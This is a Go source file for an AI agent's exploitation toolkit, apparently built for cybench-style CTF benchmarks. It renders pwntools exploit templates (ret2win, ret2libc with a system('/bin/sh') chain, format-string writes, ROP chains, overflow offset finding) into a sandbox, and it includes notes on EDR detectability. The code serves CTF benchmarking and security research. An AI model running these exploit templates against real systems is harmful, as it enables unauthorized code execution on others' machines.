package wrapper

import (
	"context"
	"errors"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"time"
)

// PwntoolsExecWrapper emits a pwntools-shaped solver script from a
// small archetype catalogue and drops it into the engagement
// sandbox. Companion to write_file: write_file is content-agnostic;
// pwntools_exec is opinionated about pwn-archetype shape so the
// model doesn't have to reconstruct pwntools idioms from
// pre-training memory at the Gemma-4-31B weight class.
//
// Motivating gap: at v0.4.7-v0.4.9 the held-out cybench rev / pwn
// tier (packedaway, lootstash, flecks_of_gold) produced
// shape-correct but value-wrong solvers when the model wrote them
// from scratch. Curated pwntools skeletons for the 5 most common
// archetypes give the agent a working scaffold; the model only
// needs to fill the offset / target-address fields.
//
// Coverage (v0.4.9):
//
//	ret2win       -- classic stack overflow to a win() symbol
//	ret2libc      -- libc base resolution + system("/bin/sh") chain
//	fmtstr        -- format-string read/write via %n / %s
//	rop_chain     -- ROP-gadget chain (placeholder for objdump/ROPgadget feed)
//	simple_bof    -- pattern-create + offset finder, no PIE
//
// The wrapper deliberately mirrors write_file's sandbox-bridge
// semantics (SandboxContainer -> docker exec tee), path allowlist,
// and size cap. The differentiator is content: callers pick from
// the catalogue rather than supplying arbitrary code.
//
// Side-effect declaration: filesystem_write. Risk tier T2 (same as
// write_file): emits a file, does NOT execute. The shell_exec /
// python3 invocation that runs the solver is a separate plan step
// under separate gate review.
type PwntoolsExecWrapper struct {
	// EngagementWorkspaceRoot mirrors WriteFileWrapper.
	EngagementWorkspaceRoot string

	// AllowAbsolutePrefixes mirrors WriteFileWrapper.
	AllowAbsolutePrefixes []string
}

// Name returns the wrapper identifier.
func (PwntoolsExecWrapper) Name() string { return "pwntools_exec" }

// Description returns a short summary.
func (PwntoolsExecWrapper) Description() string {
	return "Render a curated pwntools solver template (ret2win|ret2libc|fmtstr|rop_chain|simple_bof) and drop it in the engagement sandbox (T2)"
}

// RiskTier declares the risk class.
func (PwntoolsExecWrapper) RiskTier() string { return "T2" }

// Category declares the tool category. Same rationale as
// write_file: the artifact almost always feeds an exploitation
// step, so it inherits exploitation-tier governance even though
// the wrapper itself is a filesystem write.
func (PwntoolsExecWrapper) Category() string { return "exploitation" }

// BurnClass declares detectability. Low at network level; a file
// write under /root/ is visible to a file-watching EDR but the
// content itself is unexecuted bytes until python3 runs it.
func (PwntoolsExecWrapper) BurnClass() string { return "low" }

// SideEffectsDeclared returns the side-effect categories.
func (PwntoolsExecWrapper) SideEffectsDeclared() []string {
	return []string{"filesystem_write"}
}

// PwntoolsArchetypes are the supported solver shapes. Adding a new
// archetype requires adding both a renderer (renderPwntools*) and a
// test case (TestRender*) so the catalogue stays auditable.
var PwntoolsArchetypes = []string{
	"ret2win",
	"ret2libc",
	"fmtstr",
	"rop_chain",
	"simple_bof",
}

// Validate inspects Invocation params and rejects malformed
// requests without touching disk.
func (w PwntoolsExecWrapper) Validate(inv Invocation) error {
	if inv.Target == "" {
		return errors.New("pwntools_exec: target required")
	}
	if _, err := w.resolvePath(inv); err != nil {
		return err
	}
	archV, ok := inv.Params["archetype"]
	if !ok {
		return errors.New("pwntools_exec: params.archetype required (one of " + strings.Join(PwntoolsArchetypes, ", ") + ")")
	}
	arch, ok := archV.(string)
	if !ok {
		return errors.New("pwntools_exec: params.archetype must be string")
	}
	if !pwntoolsArchetypeKnown(arch) {
		return fmt.Errorf("pwntools_exec: archetype %q unknown (one of %s)",
			arch, strings.Join(PwntoolsArchetypes, ", "))
	}
	// archetype-specific param checks
	switch arch {
	case "ret2win", "ret2libc", "simple_bof":
		if _, ok := inv.Params["target_binary"]; !ok {
			return fmt.Errorf("pwntools_exec: archetype %q requires params.target_binary", arch)
		}
	}
	return nil
}

// Execute renders the chosen archetype template and writes it to
// the resolved path (host mode) or into SandboxContainer via
// `docker exec tee` (sandbox mode).
func (w PwntoolsExecWrapper) Execute(ctx context.Context, inv Invocation) (*Output, error) {
	started := time.Now().UTC()
	out := &Output{StartedAt: started}

	path, err := w.resolvePath(inv)
	if err != nil {
		return nil, err
	}
	arch, _ := inv.Params["archetype"].(string)
	content := renderPwntoolsTemplate(arch, inv.Params)

	if inv.SandboxContainer != "" {
		// sandbox mode: docker exec tee
		cmd := exec.CommandContext(ctx, "docker", "exec", "-i",
			inv.SandboxContainer, "tee", path)
		cmd.Stdin = strings.NewReader(content)
		_, runErr := cmd.CombinedOutput()
		if runErr != nil {
			out.ExitCode = 1
			out.CompletedAt = time.Now().UTC()
			out.Duration = out.CompletedAt.Sub(started)
			return out, fmt.Errorf("pwntools_exec: sandbox write %s: %w", path, runErr)
		}
	} else {
		if err := os.MkdirAll(filepath.Dir(path), 0o755); err != nil {
			return nil, fmt.Errorf("pwntools_exec: mkdir parent: %w", err)
		}
		if err := os.WriteFile(path, []byte(content), 0o644); err != nil {
			return nil, fmt.Errorf("pwntools_exec: write %s: %w", path, err)
		}
	}

	out.CompletedAt = time.Now().UTC()
	out.Duration = out.CompletedAt.Sub(started)
	out.SideEffects = []string{"filesystem_write"}
	out.Findings = []Finding{
		{
			Kind:          "pwntools_template_emitted",
			Asset:         inv.Target,
			Severity:      "info",
			Title:         fmt.Sprintf("pwntools %s template written to %s", arch, path),
			EvidenceClass: EvidenceObserved,
			Detail: map[string]any{
				"archetype":    arch,
				"path":         path,
				"sandbox":      inv.SandboxContainer != "",
				"content_size": len(content),
				"next_step":    "shell_exec python3 " + path,
			},
		},
	}
	return out, nil
}

// resolvePath enforces the same policy as WriteFileWrapper.resolvePath
// but takes the path from params.path with a sensible pwn-archetype
// default (/root/solver.py) when unset. Cross-platform detection:
// we treat a leading "/" as a Linux absolute path BEFORE
// filepath.Clean rewrites slashes on Windows build hosts, so
// allowlist prefix checks behave identically on Linux and Windows.
func (w PwntoolsExecWrapper) resolvePath(inv Invocation) (string, error) {
	pathV, ok := inv.Params["path"]
	var raw string
	if !ok {
		raw = "/root/solver.py"
	} else {
		s, sok := pathV.(string)
		if !sok {
			return "", errors.New("pwntools_exec: params.path must be string")
		}
		raw = s
	}
	if strings.Contains(raw, "..") {
		return "", fmt.Errorf("pwntools_exec: path %q contains traversal", raw)
	}
	linuxAbs := strings.HasPrefix(raw, "/")
	cleaned := filepath.Clean(raw)
	abs := filepath.IsAbs(cleaned) || linuxAbs

	if !abs {
		// Relative -> join under workspace root.
		root := w.EngagementWorkspaceRoot
		if root == "" {
			root = filepath.Join(os.TempDir(), "auspex-pwntools-exec")
		}
		return filepath.Join(root, cleaned), nil
	}

	// Absolute -> must match an allowed prefix. Compare against the
	// ORIGINAL forward-slash form so the check is OS-portable.
	prefixes := w.AllowAbsolutePrefixes
	if len(prefixes) == 0 {
		prefixes = DefaultWriteFileAbsolutePrefixes
	}
	for _, p := range prefixes {
		if strings.HasPrefix(raw+"/", p) || strings.HasPrefix(raw, p) {
			return raw, nil
		}
	}
	return "", fmt.Errorf("pwntools_exec: absolute path %q outside allowlist %v",
		raw, prefixes)
}

func pwntoolsArchetypeKnown(arch string) bool {
	for _, a := range PwntoolsArchetypes {
		if a == arch {
			return true
		}
	}
	return false
}

// renderPwntoolsTemplate dispatches to the per-archetype renderer.
// Each renderer is deterministic given the same params, so two
// callers asking for the same archetype get byte-identical output
// -- important for replay-manifest reproducibility.
func renderPwntoolsTemplate(archetype string, params map[string]any) string {
	switch archetype {
	case "ret2win":
		return renderPwntoolsRet2Win(params)
	case "ret2libc":
		return renderPwntoolsRet2Libc(params)
	case "fmtstr":
		return renderPwntoolsFmtstr(params)
	case "rop_chain":
		return renderPwntoolsRopChain(params)
	case "simple_bof":
		return renderPwntoolsSimpleBof(params)
	}
	return "# pwntools_exec: unknown archetype (validation should have caught this)\n"
}

func paramString(p map[string]any, key, def string) string {
	if v, ok := p[key]; ok {
		if s, sok := v.(string); sok && s != "" {
			return s
		}
	}
	return def
}

func paramInt(p map[string]any, key string, def int) int {
	if v, ok := p[key]; ok {
		switch x := v.(type) {
		case int:
			return x
		case int64:
			return int(x)
		case float64:
			return int(x)
		}
	}
	return def
}

func renderPwntoolsRet2Win(p map[string]any) string {
	binPath := paramString(p, "target_binary", "/root/vuln")
	host := paramString(p, "host", "")
	port := paramInt(p, "port", 0)
	offset := paramInt(p, "offset", 0)
	winSym := paramString(p, "win_symbol", "win")

	io := "io = process(BIN)"
	if host != "" && port != 0 {
		io = fmt.Sprintf("io = remote(%q, %d)", host, port)
	}
	offsetLine := "OFFSET = 0  # FILL: cyclic_find from a pattern crash; or run simple_bof first"
	if offset > 0 {
		offsetLine = fmt.Sprintf("OFFSET = %d", offset)
	}
	return fmt.Sprintf(`#!/usr/bin/env python3
# auspex/pwntools_exec ret2win template -- v0.4.9
from pwn import *

context.log_level = "warning"
BIN = %q

elf = ELF(BIN)
%s
win_addr = elf.symbols[%q]
payload  = b"A" * OFFSET + p64(win_addr)

%s
io.sendline(payload)
io.interactive()
`, binPath, offsetLine, winSym, io)
}

func renderPwntoolsRet2Libc(p map[string]any) string {
	binPath := paramString(p, "target_binary", "/root/vuln")
	host := paramString(p, "host", "")
	port := paramInt(p, "port", 0)
	offset := paramInt(p, "offset", 0)
	libcPath := paramString(p, "libc_path", "/lib/x86_64-linux-gnu/libc.so.6")

	io := "io = process(BIN)"
	if host != "" && port != 0 {
		io = fmt.Sprintf("io = remote(%q, %d)", host, port)
	}
	offsetLine := "OFFSET = 0  # FILL: cyclic_find from a pattern crash"
	if offset > 0 {
		offsetLine = fmt.Sprintf("OFFSET = %d", offset)
	}
	return fmt.Sprintf(`#!/usr/bin/env python3
# auspex/pwntools_exec ret2libc template -- v0.4.9
from pwn import *

context.log_level = "warning"
BIN  = %q
LIBC = %q

elf  = ELF(BIN)
libc = ELF(LIBC)
%s

# Step 1: leak a libc address (usually via puts(puts_got)).
rop1     = ROP(elf)
pop_rdi  = rop1.find_gadget(["pop rdi", "ret"]).address
ret      = rop1.find_gadget(["ret"]).address
payload1 = b"A"*OFFSET + p64(pop_rdi) + p64(elf.got["puts"]) + p64(elf.plt["puts"]) + p64(elf.symbols["main"])

%s
io.sendlineafter(b">", payload1)
leak = u64(io.recvline().strip().ljust(8, b"\x00"))
log.info("leaked puts = %%#x", leak)
libc.address = leak - libc.symbols["puts"]
log.info("libc base   = %%#x", libc.address)

# Step 2: ret2libc system("/bin/sh").
binsh   = next(libc.search(b"/bin/sh"))
payload2 = b"A"*OFFSET + p64(ret) + p64(pop_rdi) + p64(binsh) + p64(libc.symbols["system"])
io.sendlineafter(b">", payload2)
io.interactive()
`, binPath, libcPath, offsetLine, io)
}

func renderPwntoolsFmtstr(p map[string]any) string {
	host := paramString(p, "host", "")
	port := paramInt(p, "port", 0)
	binPath := paramString(p, "target_binary", "/root/vuln")
	offset := paramInt(p, "fmt_offset", 6)

	io := fmt.Sprintf("io = process(%q)", binPath)
	if host != "" && port != 0 {
		io = fmt.Sprintf("io = remote(%q, %d)", host, port)
	}
	return fmt.Sprintf(`#!/usr/bin/env python3
# auspex/pwntools_exec fmtstr template -- v0.4.9
from pwn import *

context.log_level = "warning"
FMT_OFFSET = %d  # FILL: send "%%p,%%p,%%p,..." to find where input lands

%s

# Read mode -- leak via %%s at FMT_OFFSET pointing to a known got entry.
# Write mode -- fmtstr_payload(FMT_OFFSET, {target_addr: target_value})
# Example: io.sendline(fmtstr_payload(FMT_OFFSET, {elf.got["exit"]: elf.symbols["win"]}))

io.interactive()
`, offset, io)
}

func renderPwntoolsRopChain(p map[string]any) string {
	binPath := paramString(p, "target_binary", "/root/vuln")
	host := paramString(p, "host", "")
	port := paramInt(p, "port", 0)
	offset := paramInt(p, "offset", 0)

	io := "io = process(BIN)"
	if host != "" && port != 0 {
		io = fmt.Sprintf("io = remote(%q, %d)", host, port)
	}
	offsetLine := "OFFSET = 0  # FILL: cyclic_find from a pattern crash"
	if offset > 0 {
		offsetLine = fmt.Sprintf("OFFSET = %d", offset)
	}
	return fmt.Sprintf(`#!/usr/bin/env python3
# auspex/pwntools_exec rop_chain template -- v0.4.9
from pwn import *

context.log_level = "warning"
BIN = %q

elf  = ELF(BIN)
rop  = ROP(elf)
%s

# Build chain. Replace placeholders after dumping gadgets with
# rop.dump() or ROPgadget --binary BIN.
pop_rdi = rop.find_gadget(["pop rdi", "ret"]).address
ret     = rop.find_gadget(["ret"]).address

# Example: call execve("/bin/sh") via syscall, or chain system().
# For static binaries, prefer SROP / sigreturn frames -- not shown.

payload = b"A"*OFFSET
payload += p64(ret)         # stack alignment
payload += p64(pop_rdi)
# payload += p64(addr_of_binsh_string_in_BIN)
# payload += p64(elf.plt["system"])

%s
io.sendline(payload)
io.interactive()
`, binPath, offsetLine, io)
}

func renderPwntoolsSimpleBof(p map[string]any) string {
	binPath := paramString(p, "target_binary", "/root/vuln")
	host := paramString(p, "host", "")
	port := paramInt(p, "port", 0)
	patternLen := paramInt(p, "pattern_len", 200)

	io := fmt.Sprintf("io = process(%q)", binPath)
	if host != "" && port != 0 {
		io = fmt.Sprintf("io = remote(%q, %d)", host, port)
	}
	return fmt.Sprintf(`#!/usr/bin/env python3
# auspex/pwntools_exec simple_bof template -- v0.4.9
#
# Step 1: send a cyclic pattern, observe RIP/RSP after crash, then
# pass the crashing 8-byte qword back through cyclic_find() to get
# the precise overflow offset.

from pwn import *

context.log_level = "warning"
PATTERN_LEN = %d

%s
pattern = cyclic(PATTERN_LEN, n=8)
io.sendline(pattern)

# After the crash, inspect /proc/<pid>/maps + the core dump for the
# RIP value. Pass it to cyclic_find(n=8) to locate the offset.
# Example: print(cyclic_find(0x6161616161616167, n=8))

io.interactive()
`, patternLen, io)
}
